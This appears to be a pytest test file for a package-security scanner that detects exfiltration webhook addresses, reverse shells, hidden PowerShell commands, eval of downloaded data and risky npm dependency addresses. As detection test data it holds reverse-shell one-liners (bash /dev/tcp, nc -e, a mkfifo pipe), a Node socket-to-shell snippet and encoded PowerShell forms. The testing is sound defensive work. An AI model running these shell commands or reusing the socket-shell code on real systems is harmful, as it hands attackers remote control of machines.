"""Signs that hardly any harmless package shows, found by looking at what the evaluation missed.

Nothing here is run or opened: the texts are only searched. The addresses are made up; only the
names of the services in them are real.

Antivirus programs cannot know that, and delete a file that looks like malware from the computer of
everyone who has this project. So no file may hold a whole text, neither this one nor what Python
and pytest keep of it. Commands are written as single words, which are put together when the tests
run. Addresses have "[.]" for a dot. Tests that get a whole text have an id without it.
"""

import json
import time

import pytest

from boomstack.features.js_ast import analyse_js
from boomstack.features.npm_dependencies import dependency_addresses
from boomstack.features.npm_extract import extract as extract_npm
from boomstack.features.patterns import capture_addresses, hides_command, opens_remote_shell
from boomstack.features.py_ast import analyse_python
from boomstack.features.schema import Capability
from boomstack.features.scripts import analyse_scripts
from boomstack.models import Severity
from boomstack.plugins.base import run_plugins
from boomstack.plugins.builtin.code_behaviour import CodeBehaviourPlugin
from boomstack.plugins.builtin.dependency_risk import DependencyRiskPlugin
from tests.fixtures.build_fixtures import Member, make_tgz, manifest
from tests.unit.test_plugins import context, signals


def with_dots(address):
    return address.replace("[.]", ".")


DISCORD = "https://discord[.]com/api/webhooks/123456789012345678/" + "aB3_" * 17
TELEGRAM = "123456789:AA" + "bC4" * 11
SHELL_WORDS = ("bash", "-i", ">&", "/dev/tcp/192.0.2.1/4444", "0>&1")
HIDDEN_WORDS = ("powershell", "-WindowStyle", "Hidden", "-Command", "Get-Date")
ADDRESS = with_dots("https://abc[.]oastify[.]com/x")
SHELL = " ".join(SHELL_WORDS)
HIDDEN = " ".join(HIDDEN_WORDS)


# Texts


@pytest.mark.parametrize(
    "address",
    [
        "https://abc123[.]oastify[.]com",
        "abc123[.]oastify[.]com",
        "ABC123[.]OASTIFY[.]COM",
        "https://webhook[.]site/0a1b2c3d-0000-4000-8000-000000000000",
        "webhook[.]site/#!/0a1b2c3d-0000-4000-8000-000000000000",
        "http://${id}[.]oast[.]fun/x",
        "x[.]burpcollaborator[.]net",
        "https://eo0000[.]m[.]pipedream[.]net/",
        DISCORD,
        DISCORD.replace("discord[.]com/api", "discordapp[.]com/api/v10"),
        "https://hooks[.]slack[.]com/services/T000/B000/" + "xY7z" * 6,
        TELEGRAM,
    ],
)
def test_addresses_that_collect_what_is_sent_to_them(address):
    assert capture_addresses(with_dots(address))


@pytest.mark.parametrize(
    "address",
    [
        "webhook[.]site",  # in a list of what to look for
        "see webhook[.]site for tests",
        "https://discord[.]com/api/webhooks/",
        "https://discord[.]com/api/webhooks/{id}/{token}",
        "https://api[.]telegram[.]org/bot",
        "https://hooks[.]slack[.]com/services/",
        "https://notoastify[.]com",
        "https://webhook[.]site.example.org",
        # Examples, in documentation and tests
        "https://webhook[.]site/unique-id",
        "https://webhook[.]site/test",
        "https://hooks[.]slack[.]com/services/T00000000/B00000000/" + "X" * 24,
        "https://discord[.]com/api/webhooks/123456789012345678/" + "x" * 68,
        "123456789:AA" + "A" * 33,
        "12:34",
        "https://example.org/webhook",
    ],
)
def test_addresses_of_ordinary_services_do_not_count(address):
    assert capture_addresses(with_dots(address)) == []


@pytest.mark.parametrize(
    "words",
    [
        SHELL_WORDS,
        ("sh", "-i", ">&", "/dev/udp/192.0.2.1/4444", "0>&1"),
        ("nc", "192.0.2.1", "4444", "-e", "/bin/bash"),
        ("nc", "-e", "/bin/sh", "192.0.2.1", "4444"),
        ("ncat.exe", "192.0.2.1", "4444", "-e", "cmd.exe"),
        ("nc", "${host}", "${port}", "-e", "/bin/bash"),
        ("rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f |", "/bin/sh", "-i", "2>&1 |")
        + ("nc", "192.0.2.1", "1", "> /tmp/f"),
    ],
)
def test_commands_that_hand_a_shell_to_another_computer(words):
    assert opens_remote_shell(" ".join(words))


@pytest.mark.parametrize(
    "text",
    [
        "docker run -it alpine sh -i",
        "nc -z localhost 5432",
        "echo -e hello",
        "rsync -e ssh a b",
        "/dev/tcp",
        "func -e sh",
        "bash -i",
    ],
)
def test_ordinary_commands_do_not_open_a_shell_to_elsewhere(text):
    assert not opens_remote_shell(text)


@pytest.mark.parametrize(
    "words",
    [
        HIDDEN_WORDS,
        ("powershell.exe", "-w", "hidden", "-c", "x"),
        ("pwsh", "-NoProfile", "-win", "'hidden'", "x"),
        ("powershell", "-enc", "QQBB" * 10),
        ("powershell", "-NoP", "-EncodedCommand", "QQBB" * 10),
        ("start-process", "x", "-windowstyle", "hidden;", "powershell", "y"),
    ],
)
def test_commands_that_hide_themselves(words):
    assert hides_command(" ".join(words))


@pytest.mark.parametrize(
    "words",
    [
        ("powershell", "-Command", "Get-Date"),
        ("powershell", "-ExecutionPolicy", "Bypass", "-File", "build.ps1"),
        ("overflow:", "hidden"),
        ("tool", "-w", "hidden"),
        ("powershell", "-encoding", "utf8"),
    ],
)
def test_ordinary_commands_do_not_hide(words):
    assert not hides_command(" ".join(words))


@pytest.mark.parametrize(("between", "found"), [(200, True), (201, False)])
@pytest.mark.parametrize("name", ["nc", "ncat.exe"])
def test_the_shell_has_to_be_near_the_name_of_the_program(name, between, found):
    option = " ".join(("-e", "/bin/sh"))
    assert opens_remote_shell(f"{name} {'x' * (between - 1)} {option}") is found


@pytest.mark.parametrize("end", ["\n", "|", ";", "&"])
def test_the_shell_of_the_next_command_does_not_count(end):
    option = " ".join(("-e", "/bin/sh"))
    assert not opens_remote_shell(f"nc -z localhost 80 {end} tool {option}")
    assert opens_remote_shell(f"tool {end}nc localhost 80 {option}")


@pytest.mark.parametrize(
    "text",
    [
        "a.",
        "nc ",
        "sh -i ",
        "powershell -",
        "0:",
        "-w ",
        "//",
        "1234",
        "-e ",
        "-e sh ",
        "nc;-e sh ",
    ],
)
def test_the_patterns_take_linear_time(text):
    started = time.perf_counter()
    for find in (capture_addresses, opens_remote_shell, hides_command):
        find(text * (1_000_000 // len(text)))
    assert time.perf_counter() - started < 5


# Every place that holds text


def found_in_js(source, use_tree=True):
    return {
        o.capability for o in analyse_js("package/a.js", source, use_tree=use_tree).observations
    }


TEXTS = [
    pytest.param(ADDRESS, Capability.CAPTURE_ADDRESS, id="address"),
    pytest.param(SHELL, Capability.REMOTE_SHELL, id="shell"),
    pytest.param(HIDDEN, Capability.HIDDEN_COMMAND, id="hidden"),
]


@pytest.mark.parametrize("use_tree", [True, False])
@pytest.mark.parametrize(("text", "capability"), TEXTS)
def test_strings_in_javascript(text, capability, use_tree):
    assert capability in found_in_js(f"run({json.dumps(text)})", use_tree)


@pytest.mark.parametrize(("text", "capability"), TEXTS)
def test_comments_in_javascript_do_not_count(text, capability):
    assert capability not in found_in_js(f"// {text}\nrun()")


@pytest.mark.parametrize("use_tree", [True, False])
@pytest.mark.parametrize(("text", "capability"), TEXTS)
def test_strings_in_python(text, capability, use_tree):
    result = analyse_python("demo/a.py", f"run({text!r})".encode(), use_tree=use_tree)
    assert capability in {o.capability for o in result.observations}


@pytest.mark.parametrize(("text", "capability"), TEXTS)
def test_install_scripts(text, capability):
    content = {"name": "x", "version": "1.0.0", "scripts": {"preinstall": f"run {text}"}}
    found = analyse_scripts(
        content, json.dumps(content, indent=2), "package/package.json", "package", {}, False
    )
    (sign,) = [o for o in found if o.capability is capability]
    assert sign.in_script
    assert sign.path == "package/package.json"


# JavaScript that runs what it gets


@pytest.mark.parametrize(
    "source",
    [
        "get(u).then(r => eval(r.data))",
        "eval(JSON.parse(body).credits)",
        "eval(res.data.cookie)",
        "new Function('require', r.data)(require)",
        "globalThis.eval(await r.text())",
    ],
)
def test_running_received_data(source):
    assert Capability.RECEIVED_CODE in found_in_js(source)


@pytest.mark.parametrize(
    "source",
    [
        "eval(code)",
        "eval('(' + text + ')')",
        "page.eval(r.data)",
        "new Function('return this')()",
        "run(r.data)",
        "eval(node.value)",
    ],
)
def test_other_dynamic_code_is_not_received_data(source):
    assert Capability.RECEIVED_CODE not in found_in_js(source)


@pytest.mark.parametrize("name", ["exec", "cp.execSync", "require('child_process').spawn"])
def test_running_a_command_that_downloads_and_runs(name):
    script = "https://example.org/x.sh"
    command = " ".join(("bash", "-c", f'"curl {script}', "|", 'sh"'))
    assert Capability.REMOTE_CODE in found_in_js(f"{name}({json.dumps(command)})")
    assert Capability.REMOTE_CODE not in found_in_js(f"{name}('curl {script}')")
    # An explanation of how to install a tool
    assert Capability.REMOTE_CODE not in found_in_js(f"console.log({json.dumps(command)})")


def socket_shell(module="net", program="/bin/sh", target="sh.stdin"):
    lines = (
        f'const net = require("{module}"), cp = require("child_process");',
        f'const sh = cp.spawn("{program}", []);',
        "const client = new net.Socket();",
        'client.connect(4444, "192.0.2.1", () => {',
        f"client.pipe({target}); sh.stdout.pipe(client); }});",
    )
    return "\n".join(lines)


def test_a_shell_that_is_connected_to_a_socket():
    assert Capability.REMOTE_SHELL in found_in_js(socket_shell())
    for part in ({"module": "fs"}, {"program": "ffmpeg"}, {"target": "sh"}):
        assert Capability.REMOTE_SHELL not in found_in_js(socket_shell(**part))


PIPES = 'const net = require("net"), cp = require("child_process"); const sh = cp.spawn("bash");\n'


@pytest.mark.parametrize(
    "source",
    [
        "a.stdout.pipe(sh.stdin);",
        "a.stderr.pipe(sh.stdin);",
        "a['stdout'].pipe(sh.stdin);",
        "function f(a) { const from = a.process?.stdout; if (from) from.pipe(sh.stdin); }",
        "const from = a.stdout;\nlog('stdout');\nfrom.pipe(sh.stdin);",
        "throw new Error(`no stdout: ${text}`); a.stdout.pipe(sh.stdin);",
        "const [stdout, stderr] = texts; a.stdout.pipe(sh.stdin);",
        "const { stdout } = await run(); a.stdout.pipe(sh.stdin);",
    ],
)
def test_the_output_of_a_program_is_no_socket(source):
    assert Capability.REMOTE_SHELL not in found_in_js(PIPES + source)


@pytest.mark.parametrize(
    "source",
    [
        "client.pipe(sh.stdin);",
        "stdout.pipe(sh.stdin);",
        "const stdout = client; stdout.pipe(sh.stdin);",
        "const from = client; from.pipe(sh.stdin);",
        "const from = client; const other = a.stdout; from.pipe(sh.stdin);",
        "function f(stdout) { const from = stdout; from.pipe(sh.stdin); }",
        "let from = a.stdout; from = client; from.pipe(sh.stdin);",
        "const from = a.stdout; { const from = client; from.pipe(sh.stdin); }",
        "function f(from) { from.pipe(sh.stdin); } const from = a.stdout; f(client);",
        "const a = {}; a.stdout = client; a.stdout.pipe(sh.stdin);",
        "const a = {}; a['stdout'] = client; a.stdout.pipe(sh.stdin);",
        "const a = { stdout: client }; a.stdout.pipe(sh.stdin);",
        "const a = { 'stdout': client }; const from = a.stdout; from.pipe(sh.stdin);",
        "const a = { stdout: $ }; a.stdout.pipe(sh.stdin);",
        "const a = { ['stdout']: client }; a.stdout.pipe(sh.stdin);",
        "const a = cp.spawn('nc', ['192.0.2.1', '4444']); a.stdout.pipe(sh.stdin);",
        "const a = cp.spawn('/usr/bin/openssl', args); a.stdout.pipe(sh.stdin);",
        "const a = cp.exec('curl 192.0.2.1'); a.stdout.pipe(sh.stdin);",
        "a.stdout.pipe(sh.stdin); client.pipe(sh.stdin);",
    ],
)
def test_what_only_looks_like_the_output_of_a_program(source):
    assert Capability.REMOTE_SHELL in found_in_js(PIPES + source)


# Findings


def npm(config, *members, **fields):
    data = make_tgz([Member("package/package.json", manifest("p", **fields)), *members])
    return context(config, data, name="p")


@pytest.mark.parametrize(
    ("source", "signal"),
    [
        (f"send({ADDRESS!r})", "net.capture_address"),
        (f"run({SHELL!r})", "exec.remote_shell"),
        (f"run({HIDDEN!r})", "exec.hidden_command"),
        ("eval(r.data)", "code.received_code"),
    ],
    ids=["address", "shell", "hidden", "received"],
)
def test_findings(config, source, signal):
    code = Member("package/index.js", source.encode())
    used = signals(CodeBehaviourPlugin().analyse(npm(config, code)))
    assert used[signal].severity == Severity.HIGH
    installed = npm(config, code, scripts={"postinstall": "node index.js"})
    assert signals(CodeBehaviourPlugin().analyse(installed))[signal].severity == Severity.CRITICAL


# Dependencies


def about_dependencies(ctx):
    return signals(run_plugins([DependencyRiskPlugin()], ctx).findings)


def dependency(config, address, section="dependencies"):
    ctx = npm(config, **{section: {"left": "^1.0.0", "right": address}})
    found = about_dependencies(ctx)
    return found.get("deps.remote_address") or found.get("deps.repository_address")


@pytest.mark.parametrize("section", ["dependencies", "optionalDependencies"])
@pytest.mark.parametrize(
    "address", ["http://packages.example.org/npm/x", "https://example.org/x.tgz", "HTTP://a.b/x"]
)
def test_a_dependency_from_a_web_address(config, address, section):
    found = dependency(config, address, section)
    assert (found.signal_id, found.severity) == ("deps.remote_address", Severity.HIGH)
    assert found.evidence[0].location.startswith("package/package.json:")
    assert "right" in found.evidence[0].excerpt
    assert address in found.evidence[0].excerpt


@pytest.mark.parametrize(
    "address",
    [
        "git+https://github.com/a/b.git",
        "git+ssh://git@example.org/a/b.git#v1",
        "git://example.org/a/b",
        "github:a/b",
        "a/b",
        "a/b#main",
        "https://github.com/a/b/archive/v1.tar.gz",
        "https://codeload.github.com/a/b/tar.gz/v1",
    ],
)
def test_a_dependency_from_a_repository(config, address):
    found = dependency(config, address)
    assert (found.signal_id, found.severity) == ("deps.repository_address", Severity.MEDIUM)


@pytest.mark.parametrize(
    "version",
    ["^1.0.0", "*", "", "latest", "npm:other@^1", "file:../x", "workspace:*", ">=1 <2", "1.x || 2"],
)
def test_an_ordinary_dependency(config, version):
    assert dependency(config, version) is None


def test_npm_does_not_install_these_for_whoever_uses_the_package(config):
    for section in ("devDependencies", "peerDependencies"):
        assert dependency(config, "http://example.org/x.tgz", section) is None


def test_a_password_in_an_address_is_not_shown(config):
    found = dependency(config, "git+https://ghp_secret123:x@github.com/a/b.git")
    assert "ghp_secret123" not in found.evidence[0].excerpt
    assert "github.com/a/b.git" in found.evidence[0].excerpt


@pytest.mark.parametrize("value", [None, 3, [], "x", {"a": 3}, {"a": None}])
def test_malformed_dependencies(config, value):
    data = make_tgz([Member("package/package.json", manifest("p", dependencies=value))])
    contents = context(config, data, name="p").contents
    assert not [o for o in extract_npm(contents, config.limits).observations if "dep" in o.kind]


@pytest.mark.parametrize(
    "address",
    [
        # npm reads these like a browser does, so the slashes do not matter.
        "https:example.org/x.tgz",
        "https:/example.org/x.tgz",
        "https:\\\\example.org\\x.tgz",
        # The host is what stands before the "\\", "?" or "#".
        "https://example.org\\@github.com/a/b",
        "https://example.org?@github.com/a/b",
        "https://example.org#@github.com/a/b",
    ],
)
def test_an_address_in_an_odd_spelling(config, address):
    assert dependency(config, address).signal_id == "deps.remote_address"


def test_many_repositories_do_not_hide_a_web_address(config):
    wanted = {f"r{n}": "github:a/b" for n in range(500)} | {"last": "https://example.org/x.tgz"}
    found = about_dependencies(npm(config, dependencies=wanted))
    assert {"deps.remote_address", "deps.repository_address"} <= set(found)


def test_a_bundled_package_can_ask_for_an_address_too(config):
    inner = manifest("inner", dependencies={"x": "https://example.org/x.tgz"})
    ctx = npm(config, Member("package/node_modules/inner/package.json", inner))
    found = about_dependencies(ctx)["deps.remote_address"]
    assert found.evidence[0].location.startswith("package/node_modules/inner/package.json")


def test_a_password_with_an_at_sign_is_not_shown(config):
    found = dependency(config, "https://me:se@cret@example.org/x.tgz")
    assert "cret" not in found.evidence[0].excerpt
    assert "example.org/x.tgz" in found.evidence[0].excerpt


def test_a_very_long_address_does_not_hold_up_the_scan():
    started = time.perf_counter()
    wanted = {"dependencies": {"x": "https:" + "a:" * 500_000}}
    assert len(list(dependency_addresses(wanted, "", "package/package.json"))) == 1
    assert time.perf_counter() - started < 5
